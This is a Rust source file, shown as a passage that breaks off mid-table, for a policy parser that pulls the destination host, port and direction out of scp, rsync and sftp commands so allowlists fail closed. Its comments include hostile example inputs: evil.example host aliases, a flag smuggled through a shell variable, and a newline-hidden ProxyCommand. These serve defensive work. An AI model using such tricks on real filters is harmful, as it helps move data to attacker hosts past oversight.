//! Structured data-transfer (non-HTTP) destination extraction from a shell
//! command for the Cedar request context.
//!
//! The sibling of [`crate::egress`] for SSH-family **data transfer**:
//! `scp`, `rsync`, and `sftp`. Those move bytes to a remote host with no HTTP
//! scheme or method, so `EgressContext` — whose `http_dest` accepts only
//! `http`/`https` — emits no destination fact for them and a destination
//! allowlist fails open. This module emits the parsed remote host,
//! the effective port, and the transfer direction; the internal/external host
//! decision stays in Cedar.
//!
//! Rides the single tree-sitter pass in [`crate::parse`] exactly like
//! egress: the shell parser calls [`observe_invocation`] once per
//! already-resolved (post-wrapper, post-`bash -c`) transfer-client invocation,
//! feeding a [`TransferAccumulator`]; [`TransferAccumulator::finalize`]
//! collapses the observations into the public [`TransferContext`].
//!
//! Infallible and conservative by design. Ship decisions
//! (owner-approved):
//!
//! - **`transfer_client_seen` means "recognized client + a remote-spec-shaped
//!   or unreadable argument", NOT "the program ran".** Unlike `curl`, these
//!   programs are dual-use: `rsync -a src/ dst/` and `scp a b` are ordinary
//!   LOCAL copies. Counting mere program presence would make the canonical
//!   fail-closed allowlist
//!   (`transfer_client_seen && !(host in allowlist)`) deny every local rsync in
//!   every build script — the "blocks every local command" trap that
//!   `rejected-patterns.yaml` exists to prevent. A local-only invocation is not
//!   counted at all. A `Dynamic` positional (`scp $DEST`) IS counted, so an
//!   unreadable destination stays fail-closed rather than passing as local.
//!
//! - **`transfer_client_seen` is a REQUIRED field, not optional.**
//!   `EgressContext.egress_client_seen?` is optional only because it was
//!   retrofitted onto an already-deployed record; no schema can declare
//!   `transfer` without the field, so there is no mixed-rollout rung to shed
//!   and authors need one `has`-guard (`context has transfer`), not two.
//!
//! - **Unknown direction leaves the destination unresolved.** Interactive and
//!   batch sftp do not prove a direction. `is_upload` ORs accepted positive
//!   upload observations across the completed parse, retaining them through
//!   ambiguity and mixed direction. False means no positive evidence, not a
//!   proven download. `sftp host:file` resolves as a download.
//!
//! - **Unknown flags degrade to Unresolved.** `scp`, `rsync`, and `sftp` all
//!   have value-taking flags, so a mis-skipped flag value can land in a
//!   positional slot and resolve a WRONG host (allowlist spoof) — the same
//!   hazard the httpie family has in egress, and the same fail-closed answer.
//!   This is what makes the flag tables below safe to be incomplete: a flag we
//!   have never heard of denies under a fail-closed allowlist rather than
//!   letting its value masquerade as a destination.
//!
//! - **Connection/alias overrides degrade to Unresolved.** `-J`/`-o ProxyJump`
//!   and `-o ProxyCommand` reroute the connection, `-o HostName` replaces the
//!   destination outright, `-F` swaps in an ssh_config whose `Host` stanzas can
//!   rewrite anything, `-S`/`-D` replace the transport program, `-o
//!   ControlPath` can multiplex onto an existing connection to a different
//!   host, and rsync's `-e`/`--rsh`/`--rsync-path` replace the remote shell.
//!   Same class as curl's `--proxy`/`--resolve`. `-o` is
//!   handled by a **benign-name allowlist**: only options known not to affect
//!   where the connection goes are skipped, and any unrecognized option name
//!   forces Unresolved — so the common CI spelling
//!   `scp -o StrictHostKeyChecking=no f h:/p` still resolves while a novel
//!   destination-affecting option cannot slip through.
//!
//! ## Residual: ssh_config host aliasing is not resolvable here
//!
//! `host` is the **literal token from the command**, never DNS- or
//! ssh_config-resolved. `scp prod:/data .` against a `~/.ssh/config` carrying
//! `Host prod` / `HostName evil.example` parses to host `prod`. No static
//! parser can close that — the override flags above are forced Unresolved
//! precisely because they are the *in-command* half of this class, and the
//! out-of-command half (an ambient config file) is a documented doctrine
//! caveat, not a parser feature. Windows drive letters are the same shape:
//! `scp C:\dir h:/p` treats `C` as a host because scp itself does.
//!
//! Scope: `scp`, `rsync`, `sftp`. Out of scope and tracked separately —
//! `ssh`/`nc`/`ftp`/`telnet` (remote exec, raw TCP, cleartext) and
//! cloud-CLI object storage `rclone`/`gsutil`/`aws s3`/`gcloud storage`, which
//! address a configured remote alias rather than a host and need a different
//! field shape.

use crate::egress::InvocationArg;
use sondera_shell::url_parse::parse_url;

/// Effective port for an SSH-family transfer with no explicit port flag.
const SSH_DEFAULT_PORT: i64 = 22;
/// Effective port for an rsync daemon connection (`host::module`, `rsync://`)
/// with no explicit port.
const RSYNC_DAEMON_DEFAULT_PORT: i64 = 873;

/// Structured data-transfer destination for the Cedar request context,
/// serialized as its `TransferContext` record.
///
/// As in [`crate::egress::EgressContext`], the internal
/// [`TransferOutcome`] makes the "unresolved ⇒ no host" invariant a type-level
/// fact: only [`TransferOutcome::Resolved`] carries a target, so an unresolved
/// context has no host/port to populate. The fail-closed authoring
/// recipe (`transfer_client_seen && !(context.transfer.host in allowlist)`)
/// relies on `host` being empty whenever `ok == false`. Upload evidence is
/// retained separately in the finalized destination observation.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct TransferContext {
    outcome: TransferOutcome,
    /// The finalized pure-identity destination observation, baked in
    /// at `finalize` so `destination_observation` never re-derives from
    /// `outcome` (which folds `target_conflict`).
    destination: crate::destination::DestinationObservation,
}

impl TransferContext {
    /// Project this family into the unified destination model.
    ///
    /// PURE IDENTITY: the finalized read of the embedded
    /// [`DestinationAccumulator`], not derived from `outcome`, so it never
    /// consults `target_conflict`. A same-identity command whose only
    /// disagreement is `is_upload` (`scp a h:/x && scp h:/x b`) fails the family
    /// record closed while still naming one clear destination here.
    ///
    /// [`DestinationAccumulator`]: crate::destination::DestinationAccumulator
    pub(crate) fn destination_observation(&self) -> crate::destination::DestinationObservation {
        self.destination.clone()
    }
}

/// Default transport port for a resolved transfer `scheme`, or `None`. Single
/// source for building a transfer [`DestinationId`].
///
/// [`DestinationId`]: crate::destination::DestinationId
fn transfer_default_port(scheme: &str) -> Option<i64> {
    match scheme {
        "ssh" => Some(SSH_DEFAULT_PORT),
        "rsync" => Some(RSYNC_DAEMON_DEFAULT_PORT),
        _ => None,
    }
}

/// The canonical identity of an already-resolved transfer target.
fn transfer_target_id(t: &TransferTarget) -> crate::destination::DestinationId {
    crate::destination::DestinationId::endpoint(
        &t.scheme,
        &t.host,
        t.port,
        transfer_default_port(&t.scheme),
    )
}

/// Internal outcome of the transfer observation.
#[derive(Debug, Clone, PartialEq, Eq)]
enum TransferOutcome {
    /// Exactly one clear remote target, with a known direction, from a single
    /// recognized transfer client. The Cedar `ok` field is true only for this
    /// variant, and it is the only variant carrying a host/port/direction.
    Resolved(TransferTarget),
    /// No single clear target. `client_seen` is true when a recognized transfer
    /// client was observed on a completed parse with a remote-spec-shaped or
    /// unreadable argument but the target was unresolvable (dynamic token,
    /// multiple remote specs, unprovable direction, connection/alias override,
    /// unrecognized flag); false for local-only invocations, non-transfer
    /// commands, and incomplete parses. Surfaced as Cedar
    /// `transfer_client_seen`.
    Unresolved { client_seen: bool },
}

impl TransferContext {
    /// The recorded, Cedar-shaped form. `Resolved` fills the target fields and
    /// sets `transfer_client_seen`; the unresolved outcome emits empty/zero
    /// target fields — so `host == ""` whenever `ok == false`, which the
    /// fail-closed authoring recipe depends on.
    pub(crate) fn to_record(&self) -> crate::facts::ShellTransferFacts {
        match &self.outcome {
            TransferOutcome::Resolved(t) => crate::facts::ShellTransferFacts {
                ok: true,
                host: t.host.clone(),
                port: t.port,
                is_upload: t.is_upload,
                transfer_client_seen: true,
            },
            TransferOutcome::Unresolved { client_seen } => crate::facts::ShellTransferFacts {
                ok: false,
                host: String::new(),
                port: 0,
                is_upload: self.destination.data_outbound(),
                transfer_client_seen: *client_seen,
            },
        }
    }
}

/// A single resolved transfer destination, valid only when exactly one was seen
/// across the whole command with a provable direction.
#[derive(Debug, Clone, PartialEq, Eq)]
struct TransferTarget {
    scheme: String,
    host: String,
    port: i64,
    /// True iff the transfer moves bytes local → remote. Only constructible
    /// when the direction was provable; unknown-direction invocations degrade
    /// to [`TransferOutcome::Unresolved`] instead of reporting `false`.
    is_upload: bool,
}

/// Accumulates transfer observations across an entire shell parse — every
/// recognized transfer-client invocation, including those nested in `bash -c`,
/// `eval`, and command substitutions.
#[derive(Debug, Default, Clone, PartialEq, Eq)]
pub(crate) struct TransferAccumulator {
    /// Identity source of truth: `finish_*` folds one
    /// [`DestinationObservation`] per remote-shaped invocation — `Resolved` for a
    /// single clear destination, else `Unresolved`. Replaces the old
    /// `remote_invocations`/`remote_candidates` counters, so same-identity
    /// repeats converge (`scp a h:/x && scp b h:/x` resolves) instead of failing
    /// closed on invocation count. Local-only invocations fold nothing.
    ///
    /// [`DestinationObservation`]: crate::destination::DestinationObservation
    destinations: crate::destination::DestinationAccumulator,
    /// The first resolved target's record fields (scheme/host/port/is_upload),
    /// first-wins. Identity lives in `destinations`.
    target: Option<TransferTarget>,
    /// A later resolved invocation agreed on identity but differs from `target`
    /// in `is_upload`, so the family record cannot describe both and must fail
    /// closed. Not part of `DestinationId`; not consulted by
    /// `destination_observation`.
    target_conflict: bool,
}

impl TransferAccumulator {
    /// Fold a nested re-parse (`bash -c`, `eval`) into this accumulator:
    /// identity delegates to [`DestinationAccumulator::merge`], `target_conflict`
    /// ORs (plus a cross-boundary same-identity / different-`is_upload` check so a
    /// nested repeat cannot fail open where the flat form fails closed), and the
    /// first target wins.
    ///
    /// [`DestinationAccumulator::merge`]: crate::destination::DestinationAccumulator::merge
    pub(crate) fn merge(&mut self, other: TransferAccumulator) {
        self.destinations.merge(other.destinations);
        self.target_conflict |= other.target_conflict;
        if let (Some(existing), Some(incoming)) = (&self.target, &other.target)
            && transfer_target_id(existing) == transfer_target_id(incoming)
            && existing.is_upload != incoming.is_upload
        {
            self.target_conflict = true;
        }
        if self.target.is_none() {
            self.target = other.target;
        }
    }

    /// Collapse to the public [`TransferContext`]. `parse_complete` folds in the
    /// shell parse's completeness — a truncated/oversized/syntax-error parse
    /// forces Unresolved even if a partial target was found, and suppresses
    /// `client_seen` (an unreliable parse cannot be trusted to have even seen
    /// the client; the dedicated fail-closed-on-parse policy covers that event
    /// rather than every transfer rule firing at once). Mirrors
    /// [`crate::egress::EgressAccumulator::finalize`].
    pub(crate) fn finalize(&self, parse_complete: bool) -> TransferContext {
        let destination = self.destinations.finalize(parse_complete);
        let resolved = matches!(
            destination,
            crate::destination::DestinationObservation::Resolved { .. }
        ) && !self.target_conflict;
        let client_seen = !matches!(
            destination,
            crate::destination::DestinationObservation::Absent
        );
        let outcome = match (resolved, &self.target) {
            (true, Some(t)) => TransferOutcome::Resolved(t.clone()),
            _ => TransferOutcome::Unresolved { client_seen },
        };
        TransferContext {
            outcome,
            destination,
        }
    }
}

/// Fold one seen-but-unresolvable transfer invocation, byte-identically
/// `Unresolved` with `client_seen == true` and `data_outbound == false`.
fn observe_unresolved(acc: &mut TransferAccumulator) {
    acc.destinations
        .observe(crate::destination::DestinationObservation::unresolved(
            false,
        ));
}

/// True for the recognized SSH-family data-transfer programs. The shell parser
/// gates the (allocating) ordered-view construction on this before calling
/// [`observe_invocation`].
///
/// `prog` arrives via `shell::parse::normalize_program` (basename + lowercase +
/// one `.exe` strip). The set is a local `const` table rather than a registry
/// lookup: the tool registry holds model-facing tools, not shell programs.
pub(crate) fn is_transfer_program(prog: &str) -> bool {
    matches!(prog, "scp" | "rsync" | "sftp")
}

/// Observe one already-resolved (post-wrapper) shell invocation. `args` is the
/// invocation's ordered argument list (excluding the program word).
/// Non-transfer programs are ignored.
pub(crate) fn observe_invocation(
    prog: &str,
    args: &[InvocationArg],
    acc: &mut TransferAccumulator,
) {
    match prog {
        "scp" => observe_scp(args, acc),
        "rsync" => observe_rsync(args, acc),
        "sftp" => observe_sftp(args, acc),
        _ => {}
    }
}

// ─────────────────────────────────────────────────────
// shared scan state
// ─────────────────────────────────────────────────────

/// Per-invocation working state, folded into the accumulator by [`finish`].
#[derive(Default)]
struct InvocationScan {
    /// Positional arguments in command order. Direction for `scp`/`rsync` is
    /// decided by which slot holds the remote spec, so order matters.
    positionals: Vec<Positional>,
    /// Explicit port flag (`scp -P`, `sftp -P`, `rsync --port`).
    explicit_port: Option<i64>,
    saw_dynamic_spec: bool,
    saw_conn_override: bool,
    saw_unresolvable: bool,
}

/// One positional argument, classified.
enum Positional {
    /// A remote spec whose host was parsed.
    Remote(RemoteSpec),
    /// An ordinary local path.
    Local,
}

/// A parsed remote spec.
struct RemoteSpec {
    /// Canonical transport scheme for the shared destination projection.
    scheme: String,
    host: String,
    /// Port written INTO the spec itself (`rsync://host:port/…`). Beats an
    /// explicit port flag, which in turn beats [`RemoteSpec::default_port`].
    port: Option<i64>,
    /// The transport default implied by the spec's shape — 873 for an rsync
    /// daemon spec (`host::module`, `rsync://…`) rather than the SSH default.
    /// Kept separate from [`RemoteSpec::port`] so `rsync --port=8730 src/
    /// h::mod` reports 8730: a default must never outrank an explicit flag.
    default_port: Option<i64>,
    /// True iff the spec carried a non-empty path component after the host
    /// (`host:/some/path`). Only `sftp` needs this: it is what distinguishes a
    /// resolvable one-shot fetch from an unknown-direction interactive session.
    has_path: bool,
}

/// A flag value: a literal, a dynamic expansion, or absent (trailing flag).
/// A local twin of the egress module's helper — the two parsers keep their own
/// argument cursors so neither can perturb the other's flag tables.
enum Value {
    Literal(String),
    Dynamic,
    Missing,
}

/// Read the next arg as a value and advance past it.
fn next_value(args: &[InvocationArg], i: &mut usize) -> Value {
    match args.get(*i) {
        Some(InvocationArg::Literal(v)) => {
            *i += 1;
            Value::Literal(v.clone())
        }
        Some(InvocationArg::Dynamic { .. }) => {
            *i += 1;
            Value::Dynamic
        }
        None => Value::Missing,
    }
}

/// Resolve a long flag's value: the inline `--flag=value` form if present, else
/// the following argument.
fn long_value(inline: Option<String>, args: &[InvocationArg], i: &mut usize) -> Value {
    match inline {
        Some(v) => {
            *i += 1;
            Value::Literal(v)
        }
        None => {
            *i += 1;
            next_value(args, i)
        }
    }
}

/// Parse `-P`/`--port`'s value as a usable TCP port, or `None` if it is not one.
///
/// Range-checked, not merely `i64`-parsed: `-P 0`, `-P -1` and `-P 65536` are
/// rejected by real scp/sftp/rsync, so they are unreadable for exactly the reason
/// `-P abc` is, and letting them through would put a value in a REQUIRED Cedar
/// field that cannot describe any real connection. `apply_port` turns `None` into
/// a fail-closed verdict.
///
/// Scope note: this covers the `-P`/`--port` flag only. A port written into an
/// `rsync://` URL takes the `parse_url` path instead.
fn parse_port(value: &Value) -> Option<i64> {
    const VALID_PORTS: std::ops::RangeInclusive<i64> = 1..=65535;
    match value {
        Value::Literal(v) => v.parse::<i64>().ok().filter(|p| VALID_PORTS.contains(p)),
        _ => None,
    }
}

/// Record `-P`/`--port`'s value, or fail closed when it cannot be read.
///
/// A port we cannot read must NOT fall through to the default: `set_target`
/// resolves `spec.port.or(explicit_port).or(spec.default_port)` and only then
/// `unwrap_or(default_port)`, so a `None` here is indistinguishable from "no
/// `-P` was given" and the emitted `port` becomes a fabricated 22 on an
/// otherwise-Resolved record — an affirmatively wrong required field, not a
/// coarse one. Fails closed for all three non-`Some` cases:
///
/// - `Value::Dynamic` (`-P $PORT`): unknowable, same class as any other
///   dynamic value in a field-setting slot.
/// - `Value::Missing` (`-P` as the last token): there is no value to read.
/// - An unparseable `Value::Literal` (`-P abc`): real scp/sftp/rsync reject it
///   (`scp: invalid port`), so the command never runs and an Unresolved verdict
///   breaks no legitimate traffic. Mirrors the malformed-input handling the
///   egress module already applies to recognized-but-unparseable flag values.
fn apply_port(value: &Value, scan: &mut InvocationScan) {
    match parse_port(value) {
        Some(port) => scan.explicit_port = Some(port),
        None => scan.saw_unresolvable = true,
    }
}

// ─────────────────────────────────────────────────────
// remote-spec grammar
// ─────────────────────────────────────────────────────

/// URL schemes that address a transfer destination for one of the recognized
/// programs. Anything else spelled with `://` is refused rather than guessed.
const TRANSFER_URL_SCHEMES: &[&str] = &["rsync", "scp", "sftp"];

/// Classify one literal positional token.
///
/// `Err(())` means "remote-shaped but unresolvable" — the token must not be
/// treated as an innocent local path (that would let a malformed or novel spec
/// pass as a local copy and escape a fail-closed allowlist), so the caller
/// marks the invocation unresolvable.
fn classify_positional(tok: &str) -> Result<Positional, ()> {
    if tok.contains("://") {
        return classify_url(tok);
    }
    if let Some(rest) = tok.strip_prefix('[') {
        // Bracketed IPv6 literal: `[2001:db8::1]:/path`. Brackets are retained
        // in `host`, matching the egress/`url_parse` convention.
        let Some((inside, after)) = rest.split_once(']') else {
            return Err(());
        };
        let Some(path) = after.strip_prefix(':') else {
            // `[…]` with no `:` is not a remote spec; a bare bracketed token in
            // a transfer command is not a path we understand either.
            return Err(());
        };
        if inside.is_empty() {
            return Err(());
        }
        return Ok(Positional::Remote(RemoteSpec {
            scheme: "ssh".to_string(),
            host: format!("[{}]", inside.to_ascii_lowercase()),
            port: None,
            default_port: None,
            has_path: !path.is_empty(),
        }));
    }
    let Some((head, tail)) = tok.split_once(':') else {
        return Ok(Positional::Local);
    };
    // A colon that appears after a slash is part of a local path
    // (`./dir:name`, `/tmp/a:b`) — scp and rsync both read the first colon
    // BEFORE any slash as the host separator, and nothing else as one.
    if head.contains('/') {
        return Ok(Positional::Local);
    }
    // `host::module` is an rsync daemon spec.
    let (tail, daemon) = match tail.strip_prefix(':') {
        Some(module) => (module, true),
        None => (tail, false),
    };
    let host = head.rsplit_once('@').map_or(head, |(_, h)| h);
    if host.is_empty() {
        return Err(());
    }
    Ok(Positional::Remote(RemoteSpec {
        scheme: if daemon { "rsync" } else { "ssh" }.to_string(),
        host: host.to_ascii_lowercase(),
        port: None,
        // A daemon spec only implies a different DEFAULT; `--port` still wins.
        default_port: daemon.then_some(RSYNC_DAEMON_DEFAULT_PORT),
        has_path: !tail.is_empty(),
    }))
}

/// Classify a `scheme://…` positional. Only [`TRANSFER_URL_SCHEMES`] resolve;
/// any other scheme is remote-shaped-but-unresolvable rather than local.
fn classify_url(tok: &str) -> Result<Positional, ()> {
    let parsed = parse_url(tok);
    if !parsed.ok() || parsed.host().is_empty() || !TRANSFER_URL_SCHEMES.contains(&parsed.scheme())
    {
        return Err(());
    }
    // A port written into the URL is explicit and outranks everything; an
    // `rsync://` URL without one is a daemon connection, which only changes the
    // DEFAULT (so `--port` can still override it).
    let url_port = parsed.port();
    let port = (url_port > 0).then_some(url_port);
    let default_port = (parsed.scheme() == "rsync").then_some(RSYNC_DAEMON_DEFAULT_PORT);
    // `rsync://host/module` — the module is the path component, so a bare
    // `rsync://host` has none.
    let has_path = tok
        .split_once("://")
        .is_some_and(|(_, rest)| rest.split_once('/').is_some_and(|(_, p)| !p.is_empty()));
    Ok(Positional::Remote(RemoteSpec {
        scheme: if parsed.scheme() == "rsync" {
            "rsync".to_string()
        } else {
            "ssh".to_string()
        },
        host: parsed.host().to_string(),
        port,
        default_port,
        has_path,
    }))
}

/// Record a classified positional, mapping the unresolvable case onto the scan.
fn push_positional(tok: &str, scan: &mut InvocationScan) {
    match classify_positional(tok) {
        Ok(p) => scan.positionals.push(p),
        Err(()) => scan.saw_unresolvable = true,
    }
}

/// Classify an `sftp` positional. sftp's grammar is
/// `sftp [flags] [user@]host[:path]` — it has no local-path operand at all, so
/// a bare colon-less token is the DESTINATION HOST, not a local file the way
/// the same token would be under `scp`/`rsync`. Reading it with the shared
/// classifier would file `sftp evil.example` as a local copy and leave
/// `transfer_client_seen` false, which is exactly the fail-open a destination
/// allowlist must not have.
fn push_sftp_positional(tok: &str, scan: &mut InvocationScan) {
    match classify_positional(tok) {
        // Colon-bearing, bracketed, and URL forms already resolve correctly.
        Ok(Positional::Remote(spec)) => scan.positionals.push(Positional::Remote(spec)),
        // A bare token: the host with no path component, so the session is
        // interactive and the direction is unprovable (handled by
        // [`finish_sftp`]).
        Ok(Positional::Local) => {
            let host = tok.rsplit_once('@').map_or(tok, |(_, h)| h);
            if host.is_empty() {
                scan.saw_unresolvable = true;
                return;
            }
            scan.positionals.push(Positional::Remote(RemoteSpec {
                scheme: "ssh".to_string(),
                host: host.to_ascii_lowercase(),
                port: None,
                default_port: None,
                has_path: false,
            }));
        }
        Err(()) => scan.saw_unresolvable = true,
    }
}

// ─────────────────────────────────────────────────────
// ssh `-o` options
// ─────────────────────────────────────────────────────

/// ssh_config option names (lowercased) that provably do NOT change where the
/// connection goes, so `-o <name>=…` can be skipped and the command can still
/// resolve. Every other option name — including any we have not heard of —
/// forces Unresolved: `HostName`, `Port`, `ProxyJump`, `ProxyCommand`, and
/// `ControlPath`/`ControlMaster` (multiplexing onto an existing connection to
/// another host) all redirect the transfer, and an allowlist of the safe names
/// is the only form of this check that cannot be outrun by a new option.
const SSH_BENIGN_OPTIONS: &[&str] = &[
    "addkeystoagent",
    "batchmode",
    "ciphers",
    "compression",
    "connectionattempts",
    "connecttimeout",
    "fingerprinthash",
    "hostkeyalgorithms",
    "identitiesonly",
    "identityfile",
    "kexalgorithms",
    "loglevel",
    "macs",
    "numberofpasswordprompts",
    "passwordauthentication",
    "preferredauthentications",
    "pubkeyacceptedalgorithms",
    "pubkeyauthentication",
    "serveralivecountmax",
    "serveraliveinterval",
    "stricthostkeychecking",
    "updatehostkeys",
    "userknownhostsfile",
    "verifyhostkeydns",
];

/// True when an ssh option string carries a character that can only be there to
/// hide a second directive behind the first.
///
/// `apply_ssh_option` extracts a NAME and discards the rest, so the allowlist is
/// only sound while that name is the whole story. A control character breaks
/// that: ssh accepts a `-o` argument holding an embedded newline, and the name
/// test then sees only the leading directive while the trailing one rides along
/// unexamined.
///
/// Scoped to control characters, NOT whitespace generally: `-o
/// 'StrictHostKeyChecking no'` is legal ssh_config syntax and common in CI, and
/// the `split_whitespace` fallback below exists to serve it. No hand-written
/// option contains a control character.
///
/// Ordering note: today `shell::parse::literal_text` leaves `$'...'`
/// escapes undecoded, so `$'IdentityFile\x20/tmp/k\x0aProxyCommand\x20evil'`
/// arrives here with no real whitespace and misses the allowlist as ONE long
/// name — fail-closed by accident. Decoding those escapes makes the fallback
/// return `identityfile`, which IS benign, so this guard has to exist before the
/// decode lands, not after.
fn ssh_option_is_unreadable(opt: &str) -> bool {
    opt.chars().any(char::is_control)
}

/// Apply one `-o`/`--`-style ssh option value. Unrecognized or
/// destination-affecting names force Unresolved.
fn apply_ssh_option(value: &Value, scan: &mut InvocationScan) {
    let Value::Literal(opt) = value else {
        // A dynamic or missing option value could be anything, including
        // `HostName=…`.
        scan.saw_conn_override = true;
        return;
    };
    if ssh_option_is_unreadable(opt) {
        scan.saw_conn_override = true;
        return;
    }
    let name = opt
        .split_once('=')
        .map(|(n, _)| n)
        .unwrap_or_else(|| opt.split_whitespace().next().unwrap_or(opt));
    if !SSH_BENIGN_OPTIONS.contains(&name.trim().to_ascii_lowercase().as_str()) {
        scan.saw_conn_override = true;
    }
}

// ─────────────────────────────────────────────────────
// scp
// ─────────────────────────────────────────────────────

/// scp short flags that take no value (scp(1)).
const SCP_BOOL_SHORTS: &[char] = &[
    '3', '4', '6', 'A', 'B', 'C', 'O', 'p', 'q', 'R', 'r', 's', 'T', 'v',
];

/// scp short flags whose value only needs skipping so it is not mistaken for a
/// remote spec: `-c cipher`, `-i identity`, `-l limit`, `-X sftp_option`.
/// NOTE `-P` (port) and the override flags are handled explicitly before this
/// table; `-p` (preserve times) is a BOOLEAN and must never be read as a port.
const SCP_SKIP_VALUE_SHORTS: &[char] = &['c', 'i', 'l', 'X'];

/// scp short flags that redirect the connection or replace the transport, and
/// therefore force Unresolved: `-F ssh_config`, `-J destination` (ProxyJump),
/// `-S program` (transport program), `-D sftp_server_path`. Each still consumes
/// its value so it cannot surface as a positional.
const SCP_OVERRIDE_SHORTS: &[char] = &['F', 'J', 'S', 'D'];

fn observe_scp(args: &[InvocationArg], acc: &mut TransferAccumulator) {
    let mut scan = InvocationScan::default();
    // Arity axis: one splitting expansion can be a whole flag+value
    // pair, e.g. `scp -i $K f h:/p` with `K='id_rsa -o HostName=evil'` — which
    // routes around `apply_ssh_option` entirely, since the smuggled `-o` is
    // never a separate argument. Mark and keep scanning; `finish_slot_direction`
    // folds this scan's unresolvable verdict into the accumulator.
    scan.saw_unresolvable |= crate::egress::has_splitting_dynamic(args);
    let mut opts_ended = false;
    let mut i = 0;
    while i < args.len() {
        match &args[i] {
            InvocationArg::Dynamic { prefix, .. } => {
                if !opts_ended
                    && prefix
                        .as_deref()
                        .is_some_and(|prefix| observe_dynamic_scp_option(prefix, &mut scan))
                {
                    i += 1;
                    continue;
                }
                scan.saw_dynamic_spec = true;
                i += 1;
            }
            InvocationArg::Literal(tok) => {
                if opts_ended {
                    push_positional(tok, &mut scan);
                    i += 1;
                    continue;
                }
                if tok == "--" {
                    opts_ended = true;
                    i += 1;
                } else if tok.starts_with('-') && tok.len() > 1 {
                    scp_flag(tok, args, &mut i, &mut scan);
                } else {
                    push_positional(tok, &mut scan);
                    i += 1;
                }
            }
        }
    }
    finish_slot_direction(acc, scan);
}

fn observe_dynamic_scp_option(prefix: &str, scan: &mut InvocationScan) -> bool {
    if prefix.contains('\\') {
        scan.saw_unresolvable = true;
        return prefix.starts_with('-');
    }
    let Some(body) = prefix.strip_prefix('-') else {
        return false;
    };
    if body.is_empty() || prefix.starts_with("--") {
        scan.saw_unresolvable = true;
        return true;
    }
    let flag = body.chars().next().expect("non-empty short prefix");
    if SCP_BOOL_SHORTS.contains(&flag) {
        // scp does not model a value-taking option behind bundled booleans. A
        // dynamic suffix can introduce one, so the cluster stays unreadable.
        scan.saw_unresolvable = true;
        return true;
    }
    match flag {
        'P' => apply_port(&Value::Dynamic, scan),
        'o' => apply_ssh_option(&Value::Dynamic, scan),
        f if SCP_OVERRIDE_SHORTS.contains(&f) => scan.saw_conn_override = true,
        f if SCP_SKIP_VALUE_SHORTS.contains(&f) => {}
        _ => scan.saw_unresolvable = true,
    }
    true
}

fn scp_flag(tok: &str, args: &[InvocationArg], i: &mut usize, scan: &mut InvocationScan) {
    // scp has no long flags; anything spelled `--x` is unrecognized.
    if tok.starts_with("--") {
        scan.saw_unresolvable = true;
        *i += 1;
        return;
    }
    let mut chars = tok[1..].chars();
    let flag = chars.next().expect("short flag has a body");
    let attached: String = chars.collect();
    *i += 1;
    if SCP_BOOL_SHORTS.contains(&flag) {
        // Bundled booleans (`-rp`) are all boolean by construction; a
        // value-taking flag bundled behind one is not valid scp usage, so an
        // unknown remainder falls through to the unresolvable arm below.
        if !attached.is_empty() && !attached.chars().all(|c| SCP_BOOL_SHORTS.contains(&c)) {
            scan.saw_unresolvable = true;
        }
        return;
    }
    let value = if attached.is_empty() {
        next_value(args, i)
    } else {
        Value::Literal(attached)
    };
    match flag {
        'P' => apply_port(&value, scan),
        'o' => apply_ssh_option(&value, scan),
        f if SCP_OVERRIDE_SHORTS.contains(&f) => scan.saw_conn_override = true,
        f if SCP_SKIP_VALUE_SHORTS.contains(&f) => {}
        _ => scan.saw_unresolvable = true,
    }
}

// ─────────────────────────────────────────────────────
// rsync
// ─────────────────────────────────────────────────────

/// rsync short flags that take no value (rsync(1)). `-o` here is `--owner`, a
/// BOOLEAN — it is emphatically not ssh's `-o option`, and reading it as one
/// would consume the following token (possibly the remote spec).
const RSYNC_BOOL_SHORTS: &[char] = &[
    '0', '4', '6', '8', 'A', 'D', 'E', 'F', 'H', 'I', 'J', 'K', 'L', 'N', 'O', 'P', 'R', 'S', 'W',
    'X', 'a', 'b', 'c', 'd', 'g', 'h', 'i', 'k', 'l', 'm', 'n', 'o', 'p', 'q', 'r', 's', 't', 'u',
    'v', 'x', 'y', 'z',
];

/// rsync short flags whose value only needs skipping: `-B block-size`,
/// `-f filter-rule`, `-M remote-option`, `-T temp-dir`.
///
/// `-M`/`--remote-option` belongs here rather than in the override set even
/// though it forwards an arbitrary option to the REMOTE rsync process
/// (`-M --remove-source-files`): it is delivered over the connection that
/// `-e`/`--rsh` already governs, so it can change what the far end does with
/// the bytes but never which host receives them. Host allowlisting is what this
/// module feeds, so skip-value is correct — do not "harden" it into an override
/// without a destination-changing case to point at.
const RSYNC_SKIP_VALUE_SHORTS: &[char] = &['B', 'f', 'M', 'T'];

/// rsync long flags that take no value. Incomplete by design: an unlisted long
/// flag forces Unresolved rather than being guessed as a boolean.
const RSYNC_BOOL_LONGS: &[&str] = &[
    "append",
    "append-verify",
    "archive",
    "backup",
    "blocking-io",
    "checksum",
    "compress",
    "copy-dirlinks",
    "copy-links",
    "copy-unsafe-links",
    "cvs-exclude",
    "delay-updates",
    "delete",
    "delete-after",
    "delete-before",
    "delete-delay",
    "delete-during",
    "delete-excluded",
    "delete-missing-args",
    "devices",
    "dirs",
    "dry-run",
    "executability",
    "existing",
    "fake-super",
    "force",
    "from0",
    "fuzzy",
    "group",
    "hard-links",
    "human-readable",
    "ignore-errors",
    "ignore-existing",
    "ignore-missing-args",
    "ignore-times",
    "inplace",
    "itemize-changes",
    "keep-dirlinks",
    "links",
    "list-only",
    "mkpath",
    "munge-links",
    "no-implied-dirs",
    "no-motd",
    "no-whole-file",
    "numeric-ids",
    "old-args",
    "old-dirs",
    "omit-dir-times",
    "omit-link-times",
    "one-file-system",
    "open-noatime",
    "owner",
    "partial",
    "perms",
    "preallocate",
    "progress",
    "prune-empty-dirs",
    "quiet",
    "recursive",
    "relative",
    "remove-source-files",
    "safe-links",
    "size-only",
    "sparse",
    "specials",
    "stats",
    "super",
    "times",
    "update",
    "verbose",
    "whole-file",
    "xattrs",
];

/// rsync long flags whose value only needs skipping (it never changes where the
/// bytes go).
const RSYNC_SKIP_VALUE_LONGS: &[&str] = &[
    "backup-dir",
    "block-size",
    "bwlimit",
    "checksum-choice",
    "checksum-seed",
    "chmod",
    "chown",
    "compare-dest",
    "compress-choice",
    "compress-level",
    "contimeout",
    "copy-as",
    "copy-dest",
    "debug",
    "early-input",
    "exclude",
    "exclude-from",
    "filter",
    "files-from",
    "groupmap",
    "iconv",
    "include",
    "include-from",
    "info",
    "link-dest",
    "log-file",
    "log-file-format",
    "max-alloc",
    "max-delete",
    "max-size",
    "min-size",
    "modify-window",
    "out-format",
    "outbuf",
    "partial-dir",
